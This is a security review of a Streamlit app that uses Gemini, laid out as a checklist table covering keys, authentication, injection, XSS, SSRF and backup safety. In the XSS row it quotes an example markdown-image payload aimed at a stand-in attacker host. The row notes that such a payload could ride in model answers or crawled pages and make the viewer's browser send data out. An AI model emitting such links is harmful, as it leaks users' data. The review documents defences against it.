# Security review

Reviewed 19 Dec 2026 against a 20-point "why vibe-coded apps fail" checklist. Static review of the code plus automated tests;
no external penetration test. Re-run `pip-audit -r requirements.lock.txt` before each deploy.

| Area | Status | Notes |
|---|---|---|
| API keys in the frontend | OK | Streamlit runs server-side. Keys come from env/secrets, `Settings.gemini_api_key` has `repr=False`, nothing logs them. Provider error text is now scrubbed of key-shaped strings (`gemini_provider._redact`). |
| Auth / role checks | **Open by default** | There are no user accounts. Set `ARGOS_APP_PASSWORD` on any public URL (constant-time compare, delay after failures). Without it anyone with the link can spend your Gemini quota, crawl, restore, delete and change the tier. The failure delay is per session, so it slows guessing but is not a lockout. Use a long password. |
| SQL injection | OK | SQLAlchemy Core with bound parameters. The only literal SQL is fixed `PRAGMA` strings. Uploaded SQLite files are opened read-only and queried with fixed statements. |
| XSS | OK | Every dynamic value in HTML goes through `e()`. **Fixed:** markdown-rendered text (model answers, crawled/fetched pages, competitor names) is now escaped with `md()`, so an injected `![](https://attacker/?q=..)` cannot make the viewer's browser call out. |
| Passwords | N/A | The only secret is the optional app password, kept in env/secrets and never stored. |
| CORS / CSRF | OK | `enableXsrfProtection = true`; CORS left at Streamlit's default. |
| `.env` in git | OK | `.env`, `data/` are in `.gitignore`; only `.env.example` ships. |
| Rate limits | Partial | Crawler delay + robots.txt, per-run and daily provider caps, monthly SpendGuard caps. No per-IP limit on the web UI itself (use a reverse proxy if you need one). |
| IDOR | OK for this design | A workspace is chosen in server-side session state, not a URL id. The agent re-run executor filters prompt ids to the approval's own workspace. Repository by-id methods are not workspace-scoped; fine for a single-tenant app, but scope them before adding multi-user accounts. |
| Outdated packages | OK | `pip-audit` on `requirements.lock.txt`: no known vulnerabilities (19 Dec 2026). |
| SSRF / redirects | OK | Private/loopback/link-local blocked, DNS re-checked, redirects re-validated, size caps, robots.txt respected. **TLS verification is never disabled.** |
| Backup / restore | **Fixed** | Restore is atomic and non-destructive, checks marker, checksum, table/column allow-list, sizes. The checksum detects damage, not tampering (anyone can recompute it), so a backup is treated as untrusted data: restored agents come back disabled, and (new) restored approvals that were `approved`/`running` come back `pending`, so a file can never carry in a human decision. |
| Errors / logs | OK | Users see short messages; no stack traces or secrets rendered. |
| Backups of the DB itself | Your job | On hosts with an ephemeral disk, export a JSON backup (Settings → Backup) or use `DATABASE_URL`. |

Known limits: the tier selector is a demo toggle (use `ARGOS_LOCK_TIER=1` publicly); a 200 MB upload cap (`maxUploadSize`) is generous for a small host; there are no audit logs of who approved what (single shared user).
